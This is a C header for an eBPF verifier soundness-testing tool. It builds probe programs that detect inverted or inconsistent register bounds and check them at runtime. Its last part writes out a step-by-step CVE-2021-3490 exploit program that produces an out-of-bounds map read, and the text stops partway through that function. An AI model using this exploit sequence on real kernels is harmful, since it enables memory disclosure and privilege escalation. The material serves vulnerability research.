/*
 * soundness_witness.h — 32-bit witness synthesis oracle
 *
 * Goal:
 *   Turn 32-bit WF anomalies (e.g., u32_min > u32_max) into a concrete
 *   soundness check:
 *     1) Build marker witness P_A (sink returns 1)
 *     2) Build illegal witness P_B (sink writes R10=0)
 *     3) If P_A sink is reached and verifier accepts P_B => soundness bug
 */

#ifndef SOUNDNESS_WITNESS_H
#define SOUNDNESS_WITNESS_H

#include "src/common/ebpf_inst.h"
#include "src/common/bpf_syscall.h"
#include "src/common/verifier_log.h"
#include <stdint.h>
#include <string.h>
#include <limits.h>

enum witness_mode {
    WITNESS_MARKER_RETVAL = 0, /* sink returns 1 */
    WITNESS_ILLEGAL_SINK,      /* sink writes R10=0 */
};

enum witness_verdict {
    WSO_SOUND = 0,       /* sink reachable in P_A, P_B rejected */
    WSO_SOUNDNESS_BUG,   /* sink reachable in P_A, P_B accepted */
    WSO_INCONCLUSIVE,    /* marker not reached / load-run failed */
    WSO_ERROR,           /* internal construction error */
};

/* Value probe verdict: confirms verifier bounds are wrong at runtime */
enum vprobe_verdict {
    VP_CONSISTENT = 0,    /* runtime value within declared u32 bounds */
    VP_BOUNDS_MISMATCH,   /* runtime value outside declared u32 bounds */
    VP_INVERTED_BOUNDS,   /* u32_min > u32_max: empty range, any value mismatches */
    VP_CROSS_SIGN_GAP,    /* runtime value in gap between signed/unsigned ranges */
    VP_LOAD_FAILED,       /* probe program rejected by verifier */
    VP_RUN_FAILED,        /* test_run failed */
    VP_ERROR,             /* construction error */
};

struct witness_candidate {
    int      insn_idx;    /* state point from verifier log */
    int      reg_num;     /* scalar register to guard */
    int      wf_flags;    /* WF_* bitmask */
    uint32_t u32_min;
    uint32_t u32_max;
    int32_t  s32_min;
    int32_t  s32_max;
    /* 64-bit bounds (for WF_U64_ORDER / WF_S64_ORDER violations) */
    uint64_t u64_min;
    uint64_t u64_max;
    int64_t  s64_min;
    int64_t  s64_max;
};

struct witness_result {
    enum witness_verdict verdict;
    struct witness_candidate cand;
    int marker_len;
    int illegal_len;
    int marker_load_ok;
    int marker_run_err;
    uint32_t marker_retval;
    int sink_reached;
    int illegal_load_ok;
    char illegal_reject_reason[256];
};

struct vprobe_result {
    enum vprobe_verdict verdict;
    struct witness_candidate cand;
    int probe_len;
    int probe_load_ok;
    int probe_run_err;
    uint32_t runtime_u32_val;   /* actual (uint32_t)retval from test_run */
    uint64_t runtime_u64_val;   /* actual 64-bit value (from map, for 64-bit probe) */
    /* Verifier's declared bounds for R0 at EXIT, parsed from log */
    uint32_t declared_u32_min;
    uint32_t declared_u32_max;
    uint64_t declared_u64_min;
    uint64_t declared_u64_max;
    int      is_64bit;          /* 1 if this was a 64-bit probe */
};

/* ── Candidate selection from parsed verifier states ─────────────── */

static inline void fill_candidate(struct witness_candidate *out,
                                  const struct insn_state *ist,
                                  int r, int wf,
                                  const struct reg_state *rs)
{
    out->insn_idx = ist->insn_idx;
    out->reg_num = r;
    out->wf_flags = wf;
    out->u32_min = rs->u32_min_value;
    out->u32_max = rs->u32_max_value;
    out->s32_min = rs->s32_min_value;
    out->s32_max = rs->s32_max_value;
    out->u64_min = rs->umin_value;
    out->u64_max = rs->umax_value;
    out->s64_min = rs->smin_value;
    out->s64_max = rs->smax_value;
}

static inline int find_witness_candidate(const struct parsed_verifier_log *plog,
                                         struct witness_candidate *out)
{
    if (!plog || !out)
        return -1;

    /* Priority order: u32 inversion, s32, u64, s64.
     * 32-bit first because they're most directly exploitable (CVE-2021-3490).
     * 64-bit inversions are a different bug class worth detecting too. */
    int search_order[] = { WF_U32_ORDER, WF_S32_ORDER,
                           WF_U64_ORDER, WF_S64_ORDER };

    for (int pass = 0; pass < 4; pass++) {
        int wanted = search_order[pass];

        for (int i = 0; i < plog->num_insns; i++) {
            const struct insn_state *ist = &plog->insns[i];
            if (!ist->valid)
                continue;

            for (int r = 0; r < MAX_BPF_REGS; r++) {
                const struct reg_state *rs = &ist->regs[r];
                if (!rs->present || rs->type != REG_SCALAR_VALUE)
                    continue;

                int wf = check_reg_wellformedness(rs);
                if ((wf & wanted) == 0)
                    continue;

                fill_candidate(out, ist, r, wf, rs);
                return 0;
            }
        }
    }

    return -1;
}

/* ── Witness builder ─────────────────────────────────────────────── */

/*
 * Build witness program by copying prefix [0, insn_idx), then appending:
 *
 *   if wR < u32_min goto sink
 *   if wR > u32_max goto sink
 *   goto safe
 * sink:
 *   mode=MARKER:  r0 = 1; exit
 *   mode=ILLEGAL: r10 = 0; r0 = 1; exit
 * safe:
 *   r0 = 0; exit
 *
 * Any EXIT in prefix is patched to jump into the guard block.
 */
static inline int build_witness_program(const struct bpf_insn *orig_insns,
                                        int orig_len,
                                        const struct witness_candidate *cand,
                                        enum witness_mode mode,
                                        struct bpf_prog_builder *out)
{
    if (!orig_insns || !cand || !out || orig_len <= 0)
        return -1;
    if (cand->reg_num < 0 || cand->reg_num >= 10) /* only R0-R9 are writable */
        return -1;

    int prefix_len = cand->insn_idx + 1; /* include the bug-triggering insn */
    if (prefix_len < 0)
        prefix_len = 0;
    if (prefix_len > orig_len)
        prefix_len = orig_len;

    prog_builder_init(out);

    int exit_pos[256];
    int num_exits = 0;

    for (int i = 0; i < prefix_len; i++) {
        struct bpf_insn insn = orig_insns[i];
        uint8_t cls = insn.code & 0x07;
        uint8_t op = insn.code & 0xf0;

        if (insn.code == (BPF_JMP | BPF_EXIT) && num_exits < 256)
            exit_pos[num_exits++] = out->len;

        /* Keep truncated prefix valid: zero out jumps that leave prefix. */
        if ((cls == BPF_JMP || cls == BPF_JMP32) &&
            op != BPF_CALL && op != BPF_EXIT) {
            int target = i + 1 + insn.off;
            if (target < 0 || target >= prefix_len)
                insn.off = 0;
        }

        if (prog_builder_emit(out, insn) != 0)
            return -1;
    }

    int guard_start = out->len;
    int reg = cand->reg_num;

    /*
     * Choose guard comparison type based on which domain is inverted:
     *   WF_U32_ORDER (u32_min > u32_max) → unsigned JLT/JGT with u32 values
     *   WF_S32_ORDER (s32_min > s32_max) → signed JSLT/JSGT with s32 values
     */
    int use_signed = (cand->wf_flags & WF_S32_ORDER) &&
                     !(cand->wf_flags & WF_U32_ORDER);
    int32_t lo_imm, hi_imm;
    int jlt_op, jgt_op;
    if (use_signed) {
        lo_imm = cand->s32_min;
        hi_imm = cand->s32_max;
        jlt_op = BPF_JSLT;
        jgt_op = BPF_JSGT;
    } else {
        lo_imm = (int32_t)cand->u32_min;
        hi_imm = (int32_t)cand->u32_max;
        jlt_op = BPF_JLT;
        jgt_op = BPF_JGT;
    }

    if (mode == WITNESS_MARKER_RETVAL) {
        if (prog_builder_emit(out, BPF_JMP32_IMM(jlt_op, reg, lo_imm, 2)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_JMP32_IMM(jgt_op, reg, hi_imm, 1)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_JMP_A(2)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_0, 1)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_0, 0)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
            return -1;
    } else {
        if (prog_builder_emit(out, BPF_JMP32_IMM(jlt_op, reg, lo_imm, 2)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_JMP32_IMM(jgt_op, reg, hi_imm, 1)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_JMP_A(3)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_10, 0)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_0, 1)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_0, 0)) != 0)
            return -1;
        if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
            return -1;
    }

    for (int i = 0; i < num_exits; i++) {
        int pos = exit_pos[i];
        int off = guard_start - pos - 1;
        if (off < INT16_MIN || off > INT16_MAX)
            return -1;
        out->insns[pos] = BPF_JMP_A((int16_t)off);
    }

    return 0;
}

/* ── Runtime oracle: marker + illegal pair ──────────────────────── */

static inline void witness_extract_last_line(const char *log,
                                             char *out, int out_sz)
{
    if (!out || out_sz <= 0) return;
    out[0] = '\0';
    if (!log || !*log) return;

    const char *p = log;
    const char *last = p;
    while (*p) {
        if (*p == '\n' && *(p + 1))
            last = p + 1;
        p++;
    }
    int len = (int)strlen(last);
    if (len >= out_sz) len = out_sz - 1;
    memcpy(out, last, (size_t)len);
    out[len] = '\0';
}

static inline struct witness_result
run_witness_oracle(const struct bpf_insn *orig_insns, int orig_len,
                   const struct witness_candidate *cand,
                   enum bpf_prog_type prog_type)
{
    struct witness_result res;
    memset(&res, 0, sizeof(res));
    if (cand)
        res.cand = *cand;
    res.verdict = WSO_INCONCLUSIVE;

    if (!orig_insns || orig_len <= 0 || !cand) {
        res.verdict = WSO_ERROR;
        return res;
    }

    struct bpf_prog_builder marker_prog;
    if (build_witness_program(orig_insns, orig_len, cand,
                              WITNESS_MARKER_RETVAL, &marker_prog) != 0) {
        res.verdict = WSO_ERROR;
        return res;
    }
    res.marker_len = marker_prog.len;

    struct verifier_log vlog_a;
    verifier_log_init(&vlog_a, 1);
    struct prog_load_result load_a = bpf_prog_load(
        prog_type,
        marker_prog.insns, marker_prog.len,
        "GPL", &vlog_a);

    res.marker_load_ok = load_a.accepted ? 1 : 0;
    if (load_a.accepted) {
        uint8_t dummy[64] = {0};
        struct prog_test_run_result tr = bpf_prog_test_run(
            load_a.fd, dummy, sizeof(dummy), NULL, NULL, 1);
        res.marker_run_err = tr.err;
        res.marker_retval = tr.retval;
        if (tr.err == 0 && tr.retval == 1)
            res.sink_reached = 1;
        bpf_close_fd(load_a.fd);
    }
    verifier_log_free(&vlog_a);

    struct bpf_prog_builder illegal_prog;
    if (build_witness_program(orig_insns, orig_len, cand,
                              WITNESS_ILLEGAL_SINK, &illegal_prog) != 0) {
        res.verdict = WSO_ERROR;
        return res;
    }
    res.illegal_len = illegal_prog.len;

    struct verifier_log vlog_b;
    verifier_log_init(&vlog_b, 1);
    struct prog_load_result load_b = bpf_prog_load(
        prog_type,
        illegal_prog.insns, illegal_prog.len,
        "GPL", &vlog_b);
    res.illegal_load_ok = load_b.accepted ? 1 : 0;

    if (load_b.accepted) {
        bpf_close_fd(load_b.fd);
    } else {
        witness_extract_last_line(vlog_b.buf, res.illegal_reject_reason,
                                  (int)sizeof(res.illegal_reject_reason));
    }
    verifier_log_free(&vlog_b);

    if (res.sink_reached && res.illegal_load_ok)
        res.verdict = WSO_SOUNDNESS_BUG;
    else if (res.sink_reached && !res.illegal_load_ok)
        res.verdict = WSO_SOUND;
    else
        res.verdict = WSO_INCONCLUSIVE;

    return res;
}

/* ── Value probe: no conditional jumps, avoids precise tracking ─── */

/*
 * Build a "value probe" program:
 *   prefix[0..insn_idx]     (includes the bug-triggering insn)
 *   w0 = w_R_cand           (MOV32: copies 32-bit value, propagates broken bounds)
 *   exit
 *
 * No conditional jumps → no precise tracking → broken u32 bounds persist.
 * The verifier log shows R0's declared bounds at EXIT.
 * Runtime test_run gives the actual value.
 * If actual value is outside declared u32 bounds → confirmed mismatch.
 */
static inline int build_value_probe(const struct bpf_insn *orig_insns,
                                     int orig_len,
                                     const struct witness_candidate *cand,
                                     struct bpf_prog_builder *out)
{
    if (!orig_insns || !cand || !out || orig_len <= 0)
        return -1;
    if (cand->reg_num < 0 || cand->reg_num >= 10)
        return -1;

    int prefix_len = cand->insn_idx + 1;
    if (prefix_len < 0)
        prefix_len = 0;
    if (prefix_len > orig_len)
        prefix_len = orig_len;

    prog_builder_init(out);

    int exit_pos[256];
    int num_exits = 0;

    for (int i = 0; i < prefix_len; i++) {
        struct bpf_insn insn = orig_insns[i];
        uint8_t cls = insn.code & 0x07;
        uint8_t op = insn.code & 0xf0;

        if (insn.code == (BPF_JMP | BPF_EXIT) && num_exits < 256)
            exit_pos[num_exits++] = out->len;

        if ((cls == BPF_JMP || cls == BPF_JMP32) &&
            op != BPF_CALL && op != BPF_EXIT) {
            int target = i + 1 + insn.off;
            if (target < 0 || target >= prefix_len)
                insn.off = 0;
        }

        if (prog_builder_emit(out, insn) != 0)
            return -1;
    }

    int tail_start = out->len;

    /* w0 = w_R_cand  (BPF_ALU32 | BPF_MOV | BPF_X) */
    if (prog_builder_emit(out, BPF_MOV32_REG(BPF_REG_0, cand->reg_num)) != 0)
        return -1;
    /* exit */
    if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
        return -1;

    /* Patch prefix EXITs to jump to tail */
    for (int i = 0; i < num_exits; i++) {
        int pos = exit_pos[i];
        int off = tail_start - pos - 1;
        if (off < INT16_MIN || off > INT16_MAX)
            return -1;
        out->insns[pos] = BPF_JMP_A((int16_t)off);
    }

    return 0;
}

/*
 * Run value probe: load program, run with test_run, compare actual value
 * against the CANDIDATE's declared bounds from the original program.
 *
 * We use the candidate's bounds (not the probe's verifier log) because:
 * - MOV32 (w0 = w_R) triggers zext_32_to_64() which re-derives 32-bit bounds
 *   from (correct) 64-bit bounds, effectively "fixing" the broken state
 * - The candidate's bounds reflect the verifier's actual broken internal state
 *   at the bug-triggering instruction in the original program
 */
static inline struct vprobe_result
run_value_probe(const struct bpf_insn *orig_insns, int orig_len,
                const struct witness_candidate *cand,
                enum bpf_prog_type prog_type)
{
    struct vprobe_result res;
    memset(&res, 0, sizeof(res));
    if (cand)
        res.cand = *cand;
    res.verdict = VP_ERROR;

    if (!orig_insns || orig_len <= 0 || !cand)
        return res;

    /* Use the candidate's declared u32 bounds from the original program */
    res.declared_u32_min = cand->u32_min;
    res.declared_u32_max = cand->u32_max;

    struct bpf_prog_builder probe;
    if (build_value_probe(orig_insns, orig_len, cand, &probe) != 0)
        return res;
    res.probe_len = probe.len;

    /* Load with minimal log (no need to parse probe's bounds) */
    struct verifier_log vlog;
    verifier_log_init(&vlog, 0);
    struct prog_load_result load = bpf_prog_load(
        prog_type,
        probe.insns, probe.len,
        "GPL", &vlog);

    res.probe_load_ok = load.accepted ? 1 : 0;
    if (!load.accepted) {
        verifier_log_free(&vlog);
        res.verdict = VP_LOAD_FAILED;
        return res;
    }
    verifier_log_free(&vlog);

    /* Run the probe program */
    uint8_t dummy[64] = {0};
    struct prog_test_run_result tr = bpf_prog_test_run(
        load.fd, dummy, sizeof(dummy), NULL, NULL, 1);
    bpf_close_fd(load.fd);

    res.probe_run_err = tr.err;
    if (tr.err != 0) {
        res.verdict = VP_RUN_FAILED;
        return res;
    }

    res.runtime_u32_val = (uint32_t)tr.retval;

    /* Check: is the runtime value within the verifier's declared u32 range?
     * We compare against the ORIGINAL program's declared bounds for the
     * register at the WF-violated instruction. */
    if (res.declared_u32_min > res.declared_u32_max) {
        /* Inverted bounds: empty range, any runtime value is a mismatch.
         * This directly proves the verifier's abstract state doesn't
         * over-approximate: it claims no value is possible, but the
         * register holds a concrete value. */
        res.verdict = VP_INVERTED_BOUNDS;
    } else if (res.runtime_u32_val < res.declared_u32_min ||
               res.runtime_u32_val > res.declared_u32_max) {
        res.verdict = VP_BOUNDS_MISMATCH;
    } else if (cand->wf_flags & WF_CROSS_SIGN_U32) {
        /* Cross-sign check: the verifier says s32 ⊆ [s32_min, s32_max]
         * and u32 ⊆ [u32_min, u32_max], but these are inconsistent.
         * If the runtime value falls in the "gap" (violates the signed
         * range while being in the unsigned range), we confirm the
         * inconsistency manifests at runtime. */
        int32_t sval = (int32_t)res.runtime_u32_val;
        if (sval < cand->s32_min || sval > cand->s32_max) {
            res.verdict = VP_CROSS_SIGN_GAP;
        } else {
            res.verdict = VP_CONSISTENT;
        }
    } else {
        res.verdict = VP_CONSISTENT;
    }

    return res;
}

/* ── 64-bit value probe: store full value via map ────────────────── */

/*
 * Build a 64-bit value probe program:
 *   prefix[0..insn_idx]     (includes the bug-triggering insn)
 *   *(u32*)(r10 - 4) = 0    (key = 0)
 *   r1 = vprobe_map_fd      (LD_MAP_FD)
 *   r2 = r10 - 4            (key ptr)
 *   *(u64*)(r10 - 16) = R_cand  (store 64-bit value on stack)
 *   r3 = r10 - 16           (value ptr)
 *   r4 = 0                  (flags)
 *   call map_update_elem
 *   r0 = 0
 *   exit
 *
 * After test_run, read map[0] to get the full 64-bit runtime value.
 * No conditional jumps → no precise tracking interference.
 */
static inline int build_value_probe_64(const struct bpf_insn *orig_insns,
                                        int orig_len,
                                        const struct witness_candidate *cand,
                                        int vprobe_map_fd,
                                        struct bpf_prog_builder *out)
{
    if (!orig_insns || !cand || !out || orig_len <= 0 || vprobe_map_fd < 0)
        return -1;
    if (cand->reg_num < 0 || cand->reg_num >= 10)
        return -1;

    int prefix_len = cand->insn_idx + 1;
    if (prefix_len < 0)
        prefix_len = 0;
    if (prefix_len > orig_len)
        prefix_len = orig_len;

    prog_builder_init(out);

    int exit_pos[256];
    int num_exits = 0;

    for (int i = 0; i < prefix_len; i++) {
        struct bpf_insn insn = orig_insns[i];
        uint8_t cls = insn.code & 0x07;
        uint8_t op = insn.code & 0xf0;

        if (insn.code == (BPF_JMP | BPF_EXIT) && num_exits < 256)
            exit_pos[num_exits++] = out->len;

        if ((cls == BPF_JMP || cls == BPF_JMP32) &&
            op != BPF_CALL && op != BPF_EXIT) {
            int target = i + 1 + insn.off;
            if (target < 0 || target >= prefix_len)
                insn.off = 0;
        }

        if (prog_builder_emit(out, insn) != 0)
            return -1;
    }

    int tail_start = out->len;

    /* *(u32*)(r10 - 4) = 0  → key = 0 */
    if (prog_builder_emit(out, BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0)) != 0)
        return -1;
    /* *(u64*)(r10 - 16) = R_cand  → store full 64-bit value */
    if (prog_builder_emit(out, BPF_STX_MEM(BPF_DW, BPF_REG_10, cand->reg_num, -16)) != 0)
        return -1;
    /* r1 = vprobe_map_fd */
    if (prog_builder_emit_map_fd(out, BPF_REG_1, vprobe_map_fd) != 0)
        return -1;
    /* r2 = r10 - 4 (key ptr) */
    if (prog_builder_emit(out, BPF_MOV64_REG(BPF_REG_2, BPF_REG_10)) != 0)
        return -1;
    if (prog_builder_emit(out, BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4)) != 0)
        return -1;
    /* r3 = r10 - 16 (value ptr) */
    if (prog_builder_emit(out, BPF_MOV64_REG(BPF_REG_3, BPF_REG_10)) != 0)
        return -1;
    if (prog_builder_emit(out, BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -16)) != 0)
        return -1;
    /* r4 = 0 (BPF_ANY) */
    if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_4, 0)) != 0)
        return -1;
    /* call map_update_elem */
    if (prog_builder_emit(out, BPF_EMIT_CALL(BPF_FUNC_map_update_elem)) != 0)
        return -1;
    /* r0 = 0; exit */
    if (prog_builder_emit(out, BPF_MOV64_IMM(BPF_REG_0, 0)) != 0)
        return -1;
    if (prog_builder_emit(out, BPF_EXIT_INSN()) != 0)
        return -1;

    /* Patch prefix EXITs to jump to tail */
    for (int i = 0; i < num_exits; i++) {
        int pos = exit_pos[i];
        int off = tail_start - pos - 1;
        if (off < INT16_MIN || off > INT16_MAX)
            return -1;
        out->insns[pos] = BPF_JMP_A((int16_t)off);
    }

    return 0;
}

/*
 * Run 64-bit value probe for registers with inverted 64-bit bounds.
 * Stores the full 64-bit value in a map, reads it back after test_run.
 */
static inline struct vprobe_result
run_value_probe_64(const struct bpf_insn *orig_insns, int orig_len,
                   const struct witness_candidate *cand,
                   enum bpf_prog_type prog_type)
{
    struct vprobe_result res;
    memset(&res, 0, sizeof(res));
    if (cand)
        res.cand = *cand;
    res.verdict = VP_ERROR;
    res.is_64bit = 1;

    if (!orig_insns || orig_len <= 0 || !cand)
        return res;

    res.declared_u64_min = cand->u64_min;
    res.declared_u64_max = cand->u64_max;

    /* Create a temporary map to store the 64-bit value */
    int vprobe_map = bpf_map_create(BPF_MAP_TYPE_ARRAY,
                                     sizeof(uint32_t), sizeof(uint64_t), 1);
    if (vprobe_map < 0)
        return res;

    /* Initialize to sentinel value */
    uint32_t key = 0;
    uint64_t sentinel = 0xDEADBEEFDEADBEEFULL;
    bpf_map_update_elem(vprobe_map, &key, &sentinel, 0);

    struct bpf_prog_builder probe;
    if (build_value_probe_64(orig_insns, orig_len, cand, vprobe_map, &probe) != 0) {
        bpf_close_fd(vprobe_map);
        return res;
    }
    res.probe_len = probe.len;

    struct verifier_log vlog;
    verifier_log_init(&vlog, 0);
    struct prog_load_result load = bpf_prog_load(
        prog_type,
        probe.insns, probe.len,
        "GPL", &vlog);

    res.probe_load_ok = load.accepted ? 1 : 0;
    if (!load.accepted) {
        verifier_log_free(&vlog);
        bpf_close_fd(vprobe_map);
        res.verdict = VP_LOAD_FAILED;
        return res;
    }
    verifier_log_free(&vlog);

    /* Run the probe */
    uint8_t dummy[64] = {0};
    struct prog_test_run_result tr = bpf_prog_test_run(
        load.fd, dummy, sizeof(dummy), NULL, NULL, 1);
    bpf_close_fd(load.fd);

    if (tr.err != 0) {
        bpf_close_fd(vprobe_map);
        res.probe_run_err = tr.err;
        res.verdict = VP_RUN_FAILED;
        return res;
    }

    /* Read the 64-bit value from the map */
    uint64_t runtime_val = 0;
    if (bpf_map_lookup_elem(vprobe_map, &key, &runtime_val) != 0) {
        bpf_close_fd(vprobe_map);
        res.verdict = VP_RUN_FAILED;
        return res;
    }
    bpf_close_fd(vprobe_map);

    res.runtime_u64_val = runtime_val;
    res.runtime_u32_val = (uint32_t)runtime_val;

    /* Check 64-bit bounds */
    if (res.declared_u64_min > res.declared_u64_max) {
        res.verdict = VP_INVERTED_BOUNDS;
    } else if (runtime_val < res.declared_u64_min ||
               runtime_val > res.declared_u64_max) {
        res.verdict = VP_BOUNDS_MISMATCH;
    } else if (cand->wf_flags & WF_CROSS_SIGN_U64) {
        /* Cross-sign 64-bit: check if runtime value falls in the gap
         * between signed and unsigned ranges. */
        int64_t sval = (int64_t)runtime_val;
        if (sval < cand->s64_min || sval > cand->s64_max) {
            res.verdict = VP_CROSS_SIGN_GAP;
        } else {
            res.verdict = VP_CONSISTENT;
        }
    } else {
        res.verdict = VP_CONSISTENT;
    }

    return res;
}

/* ── Exploit probe: prove OOB map access from inverted u32 bounds ── */

/*
 * Verdict from exploit probe: does the verifier accept an OOB program?
 */
enum exploit_verdict {
    EXPLOIT_ACCEPTED = 0,  /* Verifier accepted OOB program → EXPLOITABLE */
    EXPLOIT_REJECTED,      /* Verifier rejected → bug not exploitable here */
    EXPLOIT_ERROR,         /* Build or setup error */
};

struct exploit_result {
    enum exploit_verdict verdict;
    int  prog_len;
    char reject_reason[256];
};

/*
 * Build a program that exploits the CVE-2021-3490 scalar32_min_max_and
 * early-return bug to create a verifier=0 / runtime=8 discrepancy,
 * then uses it as a map value offset for an OOB 8-byte read.
 *
 * If the verifier accepts this program, the kernel has a confirmed
 * exploitable soundness bug: it permits an OOB read past map value bounds.
 *
 * Technique (from published CVE-2021-3490 exploits):
 *
 *   Phase 1 — Trigger inverted u32 bounds:
 *     r0 = prandom()           ; unknown 32-bit
 *     r7 = r0
 *     r7 <<= 32                ; upper 32 unknown, lower 32 = 0
 *     r7 |= 1                  ; lower 32 = 1, tnum subreg const
 *     r6 = 0x100000002         ; const with bits 1 and 32 set
 *     r7 &= r6  (ALU64)       ; BUG: tnum32=0 but u32 stays {1,1}
 *                              ; __update_reg32_bounds → u32_min=1, u32_max=0
 *
 *   Phase 2 — Compound to fake constant via helper register:
 *     r7 += 1                  ; u32: {2, 1} still inverted
 *     r8 = map[0]              ; helper = 0 at runtime
 *     JMP32: if w8 > 1 → exit  ; constrain r8 to [0, 1]
 *     r7 += r8                 ; u32: {2+0, 1+1} = {2, 2} fake const
 *
 *   Phase 3 — Cross-domain propagation:
 *     w7 = w7  (MOV32)         ; zext → 64-bit: verifier=2, runtime=1
 *     r7 &= 1                  ; verifier: 2&1=0, runtime: 1&1=1
 *     r7 *= 8                  ; verifier: 0, runtime: 8
 *
 *   Phase 4 — OOB map access:
 *     ptr = map_lookup(key=0)
 *     if ptr == NULL → exit
 *     ptr += r7                ; verifier: ptr+0 (safe), runtime: ptr+8 (OOB!)
 *     r0 = *(u64*)(ptr + 0)   ; verifier: [0,8) OK, runtime: [8,16) OOB!
 *     exit
 */
static inline struct exploit_result
run_exploit_probe(void)
{
    struct exploit_result res;
    memset(&res, 0, sizeof(res));
    res.verdict = EXPLOIT_ERROR;

    /* Create a small ARRAY map: 1 entry, key=u32, value=u64 (8 bytes).
     * The OOB read goes past this 8-byte value boundary. */
    int map_fd = bpf_map_create(BPF_MAP_TYPE_ARRAY,
                                sizeof(uint32_t), sizeof(uint64_t), 1);
    if (map_fd < 0)
        return res;

    /* Initialize map[0] = 0 (helper value for r8) */
    uint32_t key = 0;
    uint64_t val = 0;
    bpf_map_update_elem(map_fd, &key, &val, 0);

    struct bpf_prog_builder pb;
    prog_builder_init(&pb);

    /* ── Phase 1: Trigger inverted u32 bounds ────────────────────── */

    /* r0 = bpf_get_prandom_u32() */
    prog_builder_emit(&pb, BPF_EMIT_CALL(BPF_FUNC_get_prandom_u32));
    /* r7 = r0 */
    prog_builder_emit(&pb, BPF_MOV64_REG(BPF_REG_7, BPF_REG_0));
    /* r7 <<= 32  (upper 32 = unknown, lower 32 = 0) */
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_LSH, BPF_REG_7, 32));
    /* r7 |= 1    (lower 32 = 1, tnum subreg const) */
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_OR, BPF_REG_7, 1));

    /* r6 = 0x100000002  (bits 1 and 32 set) */
    prog_builder_emit(&pb, BPF_MOV64_IMM(BPF_REG_6, 1));
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_LSH, BPF_REG_6, 32));
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_ADD, BPF_REG_6, 2));

    /* r7 &= r6  (ALU64 AND) → BUG: u32_min=1, u32_max=0 */
    prog_builder_emit(&pb, BPF_ALU64_REG(BPF_AND, BPF_REG_7, BPF_REG_6));

    /* ── Phase 2: Compound to fake constant ──────────────────────── */

    /* r7 += 1  → u32: {2, 1} still inverted */
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_ADD, BPF_REG_7, 1));

    /* Load helper value from map[0] into r8 */
    /* *(u32*)(r10 - 4) = 0  (key) */
    prog_builder_emit(&pb, BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0));
    /* r1 = map_fd */
    prog_builder_emit_map_fd(&pb, BPF_REG_1, map_fd);
    /* r2 = r10 - 4 */
    prog_builder_emit(&pb, BPF_MOV64_REG(BPF_REG_2, BPF_REG_10));
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4));
    /* r0 = map_lookup_elem(r1, r2) */
    prog_builder_emit(&pb, BPF_EMIT_CALL(BPF_FUNC_map_lookup_elem));
    /* if r0 == 0 goto exit_safe */
    int jmp_null1 = pb.len;
    prog_builder_emit(&pb, BPF_JMP_IMM(BPF_JEQ, BPF_REG_0, 0, 0));

    /* r8 = *(u64*)(r0 + 0)  → helper value (0 at runtime) */
    prog_builder_emit(&pb, BPF_LDX_MEM(BPF_DW, BPF_REG_8, BPF_REG_0, 0));

    /* JMP32: if w8 > 1 goto exit_safe  → constrain r8 to [0, 1] */
    int jmp_range = pb.len;
    prog_builder_emit(&pb, BPF_JMP32_IMM(BPF_JGT, BPF_REG_8, 1, 0));

    /* r7 += r8  → u32: {2+0, 1+1} = {2, 2} fake const */
    prog_builder_emit(&pb, BPF_ALU64_REG(BPF_ADD, BPF_REG_7, BPF_REG_8));

    /* ── Phase 3: Cross-domain propagation ───────────────────────── */

    /* w7 = w7  (MOV32 zext) → 64-bit: verifier=2, runtime=1 */
    prog_builder_emit(&pb, BPF_MOV32_REG(BPF_REG_7, BPF_REG_7));
    /* r7 &= 1  → verifier: 2&1=0, runtime: 1&1=1 */
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_AND, BPF_REG_7, 1));
    /* r7 *= 8  → verifier: 0, runtime: 8 */
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_MUL, BPF_REG_7, 8));

    /* ── Phase 4: OOB map access ─────────────────────────────────── */

    /* Second map_lookup for a fresh PTR_TO_MAP_VALUE */
    prog_builder_emit(&pb, BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0));
    prog_builder_emit_map_fd(&pb, BPF_REG_1, map_fd);
    prog_builder_emit(&pb, BPF_MOV64_REG(BPF_REG_2, BPF_REG_10));
    prog_builder_emit(&pb, BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4));
    prog_builder_emit(&pb, BPF_EMIT_CALL(BPF_FUNC_map_lookup_elem));
    int jmp_null2 = pb.len;
    prog_builder_emit(&pb, BPF_JMP_IMM(BPF_JEQ, BPF_REG_0, 0, 0));

    /* r0 += r7  → verifier: ptr+0 (safe), runtime: ptr+8 (OOB!) */
    prog_builder_emit(&pb, BPF_ALU64_REG(BPF_ADD, BPF_REG_0, BPF_REG_7));
    /* r0 = *(u64*)(r0 + 0) → OOB read! */
    prog_builder_emit(&pb, BPF_LDX_MEM(BPF_DW, BPF_REG_0, BPF_REG_0, 0));
    /* exit */
    prog_builder_emit(&pb, BPF_EXIT_INSN());

    /* exit_safe: r0 = 0; exit */
    int exit_safe = pb.len;
    prog_builder_emit(&pb, BPF_MOV64_IMM(BPF_REG_0, 0));
    prog_builder_emit(&pb, BPF_EXIT_INSN());

